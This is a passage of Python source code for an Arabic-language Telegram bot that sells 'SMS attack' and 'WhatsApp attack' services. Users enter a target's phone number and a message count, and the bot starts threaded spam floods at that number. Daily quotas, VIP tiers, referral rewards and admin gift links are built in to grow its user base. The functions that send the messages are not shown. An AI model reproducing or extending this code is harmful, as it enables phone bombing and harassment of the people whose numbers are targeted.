            invites_text += f"\n... و {len(referral_info['referrals_list']) - 15} أكثر"

    # إنشاء نص المشاركة بشكل صحيح
    share_text = f"انضم لأقوى بوت إرسال رسائل مجاني! 🚀\n\n• {limits['daily_sms_limit']} رسالة SMS يومياً\n• {limits['daily_whatsapp_limit']} رسالة واتساب\n• نظام دعوات ومكافآت\n\nانضم الآن: https://t.me/{bot.get_me().username}?start={referral_info['referral_code']}\n\nBot by t.me/m/iA3UAKzdNzhk"
    
    # ترميز النص بشكل صحيح
    encoded_text = urllib.parse.quote(share_text)
    invite_url = f"https://t.me/{bot.get_me().username}?start={referral_info['referral_code']}"
    share_url = f"https://t.me/share/url?url={urllib.parse.quote(invite_url)}&text={encoded_text}"

    markup = types.InlineKeyboardMarkup(row_width=2)
    
    # زر المشاركة مع رابط صحيح
    share_button = types.InlineKeyboardButton("📤 مشاركة الرابط", url=share_url)
    
    # زر نسخ الرابط
    copy_button = types.InlineKeyboardButton("📋 نسخ الرابط", callback_data=f"copy_link_{referral_info['referral_code']}")
    
    # زر نسخ الإحصائيات
    stats_button = types.InlineKeyboardButton("📊 نسخ الإحصائيات", callback_data="copy_stats")
    
    if is_admin(chat_id):
        msc_button = types.InlineKeyboardButton("🎁 إنشاء رابط MSC", callback_data="create_msc")
        markup.add(share_button, copy_button)
        markup.add(stats_button, msc_button)
    else:
        markup.add(share_button, copy_button)
        markup.add(stats_button)

    bot.send_message(chat_id, invites_text, reply_markup=markup, parse_mode='Markdown')

@bot.message_handler(commands=['stop'])
def stop_attack(message):
    chat_id = message.chat.id
    
    active_session = db.get_active_session(chat_id)
    if active_session:
        db.delete_active_session(chat_id)
        bot.send_message(chat_id, "🛑 تم إيقاف الهجوم الحالي.")
    else:
        bot.send_message(chat_id, "ℹ️ لا يوجد هجوم نشط لإيقافه.")

@bot.message_handler(commands=['help'])
def send_help(message):
    """عرض المساعدة"""
    help_text = """
📖 *دليل استخدام البوت*

🎯 *الأوامر المتاحة:*
/start - بدء استخدام البوت
/attack - بدء هجوم SMS
/whatsapp - بدء هجوم واتساب  
/invites - عرض إحصائيات الدعوات
/status - حالة النظام
/missions - عرض المهام المتاحة
/stop - إيقاف الهجوم الحالي
/help - عرض هذه الرسالة

📱 *الحدود اليومية:*
• المستوى العادي: 300 SMS, 30 واتساب
• المستوى VIP: 900 SMS, 90 واتساب
• يتم التجديد كل 24 ساعة

🎁 *نظام الدعوات:*
• ادعُ أصدقائك واحصل على مكافآت إضافية
• كل صديق ينضم = مكافأة لك وله

🎯 *نظام المهام:*
• أكمل المهام واحصل على مكافآت إضافية
• استخدم /missions لعرض المهام المتاحة

❌ *إلغاء العملية:*
• استخدم زر "❌ إلغاء العملية" لأي وقت

Bot by : t.me/m/iA3UAKzdNzhk
"""
    
    bot.send_message(message.chat.id, help_text, parse_mode='Markdown')

# ========== معالجات الخطوات ==========
def process_number_sms(message):
    chat_id = message.chat.id
    
    # التحقق من وجود جلسة نشطة
    active_session = db.get_active_session(chat_id)
    if not active_session:
        bot.send_message(chat_id, "❌ انتهت الجلسة! الرجاء البدء من جديد باستخدام /attack")
        return
    
    number = message.text.strip()
    
    # التحقق إذا كان المستخدم يريد الإلغاء
    if number == '❌ إلغاء العملية':
        db.delete_active_session(chat_id)
        bot.send_message(chat_id, "✅ تم إلغاء العملية.")
        return
    
    if not number.isdigit() or len(number) < 10:
        bot.send_message(chat_id, "❌ رقم غير صحيح! الرجاء إدخال رقم صالح (أرقام فقط).\n\nاستخدم ❌ إلغاء العملية للإلغاء")
        # لا نحذف الجلسة هنا، نعطي المستخدم فرصة أخرى
        msg = bot.send_message(chat_id, "📱 الرجاء إدخال الرقم المستهدف (بدون +):")
        bot.register_next_step_handler(msg, process_number_sms)
        return
    
    # تحديث الجلسة في قاعدة البيانات
    session_data = {'number': number, 'active': True, 'type': 'sms'}
    db.save_active_session(chat_id, session_data)
    
    limits = db.get_remaining_limits(chat_id)
    msg = bot.send_message(chat_id, f"🔢 كم رسالة SMS تريد إرسال؟ (الحد الأقصى: {limits['sms_remaining']})\n\nاستخدم ❌ إلغاء العملية للإلغاء")
    bot.register_next_step_handler(msg, process_sms_count)

def process_number_whatsapp(message):
    chat_id = message.chat.id
    
    # التحقق من وجود جلسة نشطة
    active_session = db.get_active_session(chat_id)
    if not active_session:
        bot.send_message(chat_id, "❌ انتهت الجلسة! الرجاء البدء من جديد باستخدام /whatsapp")
        return
    
    number = message.text.strip()
    
    # التحقق إذا كان المستخدم يريد الإلغاء
    if number == '❌ إلغاء العملية':
        db.delete_active_session(chat_id)
        bot.send_message(chat_id, "✅ تم إلغاء العملية.")
        return
    
    clean_number = number.replace('+', '')
    if not clean_number.isdigit() or len(clean_number) < 10:
        bot.send_message(chat_id, "❌ رقم غير صحيح! الرجاء إدخال رقم صالح.\n\nاستخدم ❌ إلغاء العملية للإلغاء")
        # لا نحذف الجلسة هنا، نعطي المستخدم فرصة أخرى
        msg = bot.send_message(chat_id, "📱 الرجاء إدخال الرقم المستهدف لواتساب:")
        bot.register_next_step_handler(msg, process_number_whatsapp)
        return
    
    # تحديث الجلسة في قاعدة البيانات
    session_data = {'number': number, 'active': True, 'type': 'whatsapp'}
    db.save_active_session(chat_id, session_data)
    
    limits = db.get_remaining_limits(chat_id)
    msg = bot.send_message(chat_id, f"🔢 كم رسالة واتساب تريد إرسال؟ (الحد الأقصى: {limits['whatsapp_remaining']})\n\nاستخدم ❌ إلغاء العملية للإلغاء")
    bot.register_next_step_handler(msg, process_whatsapp_count)

def process_sms_count(message):
    chat_id = message.chat.id
    
    # التحقق من وجود جلسة نشطة
    active_session = db.get_active_session(chat_id)
    if not active_session:
        bot.send_message(chat_id, "❌ انتهت الجلسة! الرجاء البدء من جديد.")
        return
    
    sms_count = message.text.strip()
    
    # التحقق إذا كان المستخدم يريد الإلغاء
    if sms_count == '❌ إلغاء العملية':
        db.delete_active_session(chat_id)
        bot.send_message(chat_id, "✅ تم إلغاء العملية.")
        return
    
    if not sms_count.isdigit() or int(sms_count) <= 0:
        bot.send_message(chat_id, "❌ عدد غير صحيح! الرجاء إدخال رقم أكبر من الصفر.\n\nاستخدم ❌ إلغاء العملية للإلغاء")
        # لا نحذف الجلسة هنا، نعطي المستخدم فرصة أخرى
        limits = db.get_remaining_limits(chat_id)
        msg = bot.send_message(chat_id, f"🔢 كم رسالة SMS تريد إرسال؟ (الحد الأقصى: {limits['sms_remaining']})")
        bot.register_next_step_handler(msg, process_sms_count)
        return
    
    # التحقق من عدم تجاوز الحد اليومي
    limits = db.get_remaining_limits(chat_id)
    if int(sms_count) > limits['sms_remaining']:
        bot.send_message(chat_id, f"❌ العدد يتجاوز الحد اليومي!\n📨 متبقي: {limits['sms_remaining']} رسالة\n\nاستخدم ❌ إلغاء العملية للإلغاء")
        # لا نحذف الجلسة هنا، نعطي المستخدم فرصة أخرى
        msg = bot.send_message(chat_id, f"🔢 كم رسالة SMS تريد إرسال؟ (الحد الأقصى: {limits['sms_remaining']})")
        bot.register_next_step_handler(msg, process_sms_count)
        return
    
    # الحصول على بيانات الجلسة
    active_session = db.get_active_session(chat_id)
    if not active_session:
        bot.send_message(chat_id, "❌ انتهت الجلسة! الرجاء البدء من جديد.")
        return
        
    number = active_session.get('number', '')
    
    if not number:
        bot.send_message(chat_id, "❌ حدث خطأ! الرجاء البدء من جديد باستخدام /attack")
        db.delete_active_session(chat_id)
        return
    
    bot.send_message(chat_id, "⚡️ جاري بدء هجوم SMS...")
    
    thread = threading.Thread(target=send_sms_attack, args=(chat_id, number, sms_count, chat_id))
    thread.start()

def process_whatsapp_count(message):
    chat_id = message.chat.id
    
    # التحقق من وجود جلسة نشطة
    active_session = db.get_active_session(chat_id)
    if not active_session:
        bot.send_message(chat_id, "❌ انتهت الجلسة! الرجاء البدء من جديد.")
        return
    
    whatsapp_count = message.text.strip()
    
    # التحقق إذا كان المستخدم يريد الإلغاء
    if whatsapp_count == '❌ إلغاء العملية':
        db.delete_active_session(chat_id)
        bot.send_message(chat_id, "✅ تم إلغاء العملية.")
        return
    
    if not whatsapp_count.isdigit() or int(whatsapp_count) <= 0:
        bot.send_message(chat_id, "❌ عدد غير صحيح! الرجاء إدخال رقم أكبر من الصفر.\n\nاستخدم ❌ إلغاء العملية للإلغاء")
        # لا نحذف الجلسة هنا، نعطي المستخدم فرصة أخرى
        limits = db.get_remaining_limits(chat_id)
        msg = bot.send_message(chat_id, f"🔢 كم رسالة واتساب تريد إرسال؟ (الحد الأقصى: {limits['whatsapp_remaining']})")
        bot.register_next_step_handler(msg, process_whatsapp_count)
        return
    
    # التحقق من عدم تجاوز الحد اليومي
    limits = db.get_remaining_limits(chat_id)
    if int(whatsapp_count) > limits['whatsapp_remaining']:
        bot.send_message(chat_id, f"❌ العدد يتجاوز الحد اليومي!\n💬 متبقي: {limits['whatsapp_remaining']} رسالة\n\nاستخدم ❌ إلغاء العملية للإلغاء")
        # لا نحذف الجلسة هنا، نعطي المستخدم فرصة أخرى
        msg = bot.send_message(chat_id, f"🔢 كم رسالة واتساب تريد إرسال؟ (الحد الأقصى: {limits['whatsapp_remaining']})")
        bot.register_next_step_handler(msg, process_whatsapp_count)
        return
    
    # الحصول على بيانات الجلسة
    active_session = db.get_active_session(chat_id)
    if not active_session:
        bot.send_message(chat_id, "❌ انتهت الجلسة! الرجاء البدء من جديد.")
        return
        
    number = active_session.get('number', '')
    
    if not number:
        bot.send_message(chat_id, "❌ حدث خطأ! الرجاء البدء من جديد باستخدام /whatsapp")
        db.delete_active_session(chat_id)
        return
    
    bot.send_message(chat_id, "⚡️ جاري بدء هجوم واتساب...")
    
    thread = threading.Thread(target=send_whatsapp_spam, args=(chat_id, number, whatsapp_count, chat_id))
    thread.start()

# ========== نظام MSC للأدمن فقط ==========
@bot.message_handler(commands=['msc'])
def start_msc_system(message):
    """بدء نظام MSC للهدايا والدعوات (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        bot.send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    msg = bot.send_message(chat_id, "🔐 الرجاء إدخال كلمة المرور:")
    bot.register_next_step_handler(msg, process_msc_password)

def process_msc_password(message):
    chat_id = message.chat.id
    password = message.text.strip()
    
    if password != PASSWORD:
        bot.send_message(chat_id, "❌ كلمة المرور غير صحيحة!")
        return
    
    msg = bot.send_message(chat_id, "✅ تم المصادقة بنجاح!\n\n🎁 كم رسالة تريد منحها لكل شخص ينضم من خلال رابطك؟")
    bot.register_next_step_handler(msg, process_msc_gift_count)

def process_msc_gift_count(message):
    chat_id = message.chat.id
    gift_count = message.text.strip()
    
    if not gift_count.isdigit() or int(gift_count) <= 0:
        bot.send_message(chat_id, "❌ عدد غير صحيح!")
        return
    
    user_sessions[chat_id] = {'msc_gift_count': int(gift_count)}
    
    msg = bot.send_message(chat_id, "👥 ما هو العدد الأقصى للأشخاص الذين يمكنهم الانضمام من خلال رابطك؟")
    bot.register_next_step_handler(msg, process_msc_max_users)

def process_msc_max_users(message):
    chat_id = message.chat.id
    max_users = message.text.strip()
    
    if not max_users.isdigit() or int(max_users) <= 0:
        bot.send_message(chat_id, "❌ عدد غير صحيح!")
        return
    
    msc_info = user_sessions.get(chat_id, {})
    
    # إنشاء رابط الدعوة الخاص
    referral_code = f"msc_{generate_referral_code(chat_id)}"
    invite_link = f"https://t.me/{bot.get_me().username}?start={referral_code}"
    
    response_text = f"""
🎁 *نظام MSC - رابط الهدايا الخاص*

✅ تم إنشاء رابط الهدايا بنجاح!

🎯 تفاصيل رابطك:
├ 🎁 عدد الرسائل الممنوحة: {msc_info['msc_gift_count']} لكل شخص
├ 👥 العدد الأقصى: {max_users} شخص
├ 📊 المنضمون حاليًا: 0
└ 🔗 رابطك خاص بك فقط

🔗 *رابط الهدايا الخاص بك:*
`{invite_link}`

💡 *كيف يعمل:*
- أي شخص ينضم من خلال هذا الرابط
- يحصل تلقائيًا على {msc_info['msc_gift_count']} رسالة إضافية
- يظهر إشعار لك بكل انضمام جديد
- النظام يتوقف بعد وصول {max_users} شخص
- كل شخص يمكنه استخدام الرابط مرة واحدة فقط

📢 شارك هذا الرابط مع أصدقائك ليمنحهم رسائل مجانية!
    """
    
    # حفظ إعدادات MSC في قاعدة البيانات
    cursor = db.conn.cursor()
    cursor.execute('''
        INSERT OR REPLACE INTO msc_links 
        (owner_id, referral_code, gift_count, max_users, current_users, created_date)
        VALUES (?, ?, ?, ?, ?, ?)
    ''', (chat_id, referral_code, msc_info['msc_gift_count'], int(max_users), 0, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
    db.conn.commit()
    
    markup = types.InlineKeyboardMarkup()
    share_button = types.InlineKeyboardButton("📤 مشاركة الرابط", url=f"https://t.me/share/url?url={urllib.parse.quote(invite_link)}")
    status_button = types.InlineKeyboardButton("📊 حالة الرابط", callback_data=f"msc_status_{referral_code}")
    markup.add(share_button)
    markup.add(status_button)
    
    bot.send_message(chat_id, response_text, reply_markup=markup, parse_mode='Markdown')

# ========== معالجات Callback ==========
@bot.callback_query_handler(func=lambda call: call.data == "check_subscription")
def check_subscription_callback(call):
    """التحقق من الاشتراك"""
    chat_id = call.message.chat.id
    if check_subscription(chat_id):
        bot.delete_message(chat_id, call.message.message_id)
        send_welcome(call.message)
    else:
        bot.answer_callback_query(call.id, "❌ لم تشترك بعد! اشترك ثم حاول مرة أخرى.")

@bot.callback_query_handler(func=lambda call: call.data == "create_msc")
def create_msc_callback(call):
    """إنشاء رابط MSC"""
    chat_id = call.message.chat.id
    if is_admin(chat_id):
        start_msc_system(call.message)
    else:
        bot.answer_callback_query(call.id, "❌ هذا الأمر متاح للأدمن فقط!")

@bot.callback_query_handler(func=lambda call: call.data.startswith("copy_link_"))
def copy_link_callback(call):
    """نسخ رابط الدعوة"""
    chat_id = call.message.chat.id
    referral_code = call.data.replace("copy_link_", "")
    invite_link = f"https://t.me/{bot.get_me().username}?start={referral_code}"
    
    bot.answer_callback_query(call.id, f"🔗 تم نسخ الرابط", show_alert=False)
    bot.send_message(chat_id, f"📋 *رابط دعوتك للنسخ:*\n\n`{invite_link}`", parse_mode='Markdown')

@bot.callback_query_handler(func=lambda call: call.data == "copy_stats")
def copy_stats_callback(call):
    """نسخ الإحصائيات"""
    chat_id = call.message.chat.id
    user_info = db.get_user(chat_id)
    referral_info = db.get_referral_info(chat_id)
    limits = db.get_remaining_limits(chat_id)
    
    stats_text = f"""
📊 إحصائياتي في بوت Spam SMS:

👤 معلوماتي:
• الايدي: {chat_id}
• الدعوات: {referral_info['total_referrals']}
• مرسلاتي: {user_info[9]} SMS, {user_info[10]} واتساب

📈 حدودي:
• SMS: {limits['sms_remaining']}/{limits['daily_sms_limit']}
• واتساب: {limits['whatsapp_remaining']}/{limits['daily_whatsapp_limit']}

🔗 رابط دعوتي:
https://t.me/{bot.get_me().username}?start={referral_info['referral_code']}

انضم عبر الرابط واحصل على مكافآت! 🎁
"""
    
    bot.answer_callback_query(call.id, "📊 تم نسخ الإحصائيات", show_alert=False)
    bot.send_message(chat_id, f"```\n{stats_text}\n```", parse_mode='Markdown')

@bot.callback_query_handler(func=lambda call: call.data.startswith("msc_status_"))
def msc_status_callback(call):
    """عرض حالة رابط MSC"""
    chat_id = call.message.chat.id
    if not is_admin(chat_id):
        bot.answer_callback_query(call.id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
        
    referral_code = call.data.replace("msc_status_", "")
    
    cursor = db.conn.cursor()
    cursor.execute('''
        SELECT m.gift_count, m.current_users, m.max_users, m.created_date, u.username 
        FROM msc_links m 
        LEFT JOIN users u ON m.owner_id = u.user_id 
        WHERE m.referral_code = ? AND m.owner_id = ?
    ''', (referral_code, chat_id))
    result = cursor.fetchone()
    
    if result:
        gift_count, current_users, max_users, created_date, owner_username = result
        invite_link = f"https://t.me/{bot.get_me().username}?start={referral_code}"
        
        status_text = f"""
📊 *حالة رابط MSC:*

👤 *المالك:* {owner_username or "مستخدم"}
🆔 *الايدي:* `{chat_id}`
🎁 *الهدية:* {gift_count} رسالة
👥 *المنضمون:* {current_users}/{max_users} 
📅 *تاريخ الإنشاء:* {created_date[:10]}
⏳ *المتبقي:* {max_users - current_users} مقعد

🔗 *الرابط:*
`{invite_link}`
"""
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, status_text, parse_mode='Markdown')
    else:
        bot.answer_callback_query(call.id, "❌ الرابط غير موجود!")

# ========== معالج الرسائل العامة ==========
@bot.message_handler(func=lambda message: True)
def handle_other_messages(message):
    chat_id = message.chat.id
    
    # تجاهل الرسائل القديمة
    if message.date < time.time() - 60:
        return
    
    if not check_subscription(chat_id):
        send_welcome(message)
        return
        
    # استخدام الإرسال الآمن
    safe_send_message(chat_id, "❓ أمر غير معروف! استخدم /help للمساعدة.")

# ========== النظام التلقائي ==========
def cleanup_sessions():
    """تنظيف الجلسات القديمة"""
    db.cleanup_old_sessions()
    print(f"{GREEN}✅ تم تنظيف الجلسات القديمة{RESET_COLOR}")

def start_auto_system():
    """بدء النظام التلقائي"""
    print(f"{GREEN}🚀 بدء تشغيل النظام الذكي لـ Spam SMS...{RESET_COLOR}")
    print(f"{GREEN}✅ النظام الذكي يعمل وجاهز!{RESET_COLOR}")
    return True

def start_telegram_bot():
    """تشغيل بوت التلجرام"""
    try:
        print(f"{CYAN}📱 جاري تشغيل بوت التلجرام...{RESET_COLOR}")
        bot.infinity_polling()
    except Exception as e:
        print(f"{YELLOW}⚠️  بوت التلجرام متوقف: {e}{RESET_COLOR}")

def start_scheduled_tasks():
    """بدء المهام المجدولة"""
    # نسخ قاعدة البيانات كل 10 دقائق
    schedule.every(10).minutes.do(auto_backup)
    
    # تنظيف الجلسات القديمة كل ساعة
    schedule.every(1).hours.do(cleanup_sessions)
    
    print(f"{GREEN}✅ تم بدء المهام المجدولة{RESET_COLOR}")
    
    # تشغيل المهام المجدولة في thread منفصل
    def run_scheduled():
        while True:
            schedule.run_pending()
            time.sleep(60)
    
    schedule_thread = threading.Thread(target=run_scheduled, daemon=True)
    schedule_thread.start()

def auto_backup():
    """نسخ قاعدة البيانات تلقائياً كل 10 دقائق وإرسالها للأدمن"""
    try:
        backup_path = db.backup_database()
        if backup_path:
            # إرسال إشعار للأدمن
            for admin_id in ADMIN_IDS:
                try:
                    backup_message = f"""
🔄 *نسخة احتياطية تلقائية*

✅ تم إنشاء نسخة احتياطية من قاعدة البيانات
📁 المسار: `{backup_path}`
⏰ الوقت: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
📊 حجم قاعدة البيانات: {os.path.getsize(backup_path) if os.path.exists(backup_path) else 'غير معروف'} بايت
"""
                    safe_send_message(admin_id, backup_message, parse_mode='Markdown')
                except Exception as e:
                    print(f"{RED}❌ خطأ في إرسال النسخة الاحتياطية للأدمن {admin_id}: {e}{RESET_COLOR}")
    except Exception as e:
        print(f"{RED}❌ خطأ في النسخ الاحتياطي التلقائي: {e}{RESET_COLOR}")

if __name__ == "__main__":
    cleanup_sessions()
    system_ready = start_auto_system()
    
    # بدء المهام المجدولة
    start_scheduled_tasks()
    
    if system_ready:
        telegram_thread = threading.Thread(target=start_telegram_bot, daemon=True)
        telegram_thread.start()
        
        print(f"{GREEN}✅ البوت يعمل بنجاح! استخدم Ctrl+C لإيقافه{RESET_COLOR}")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print(f"{YELLOW}⏹️  إيقاف البوت...{RESET_COLOR}")
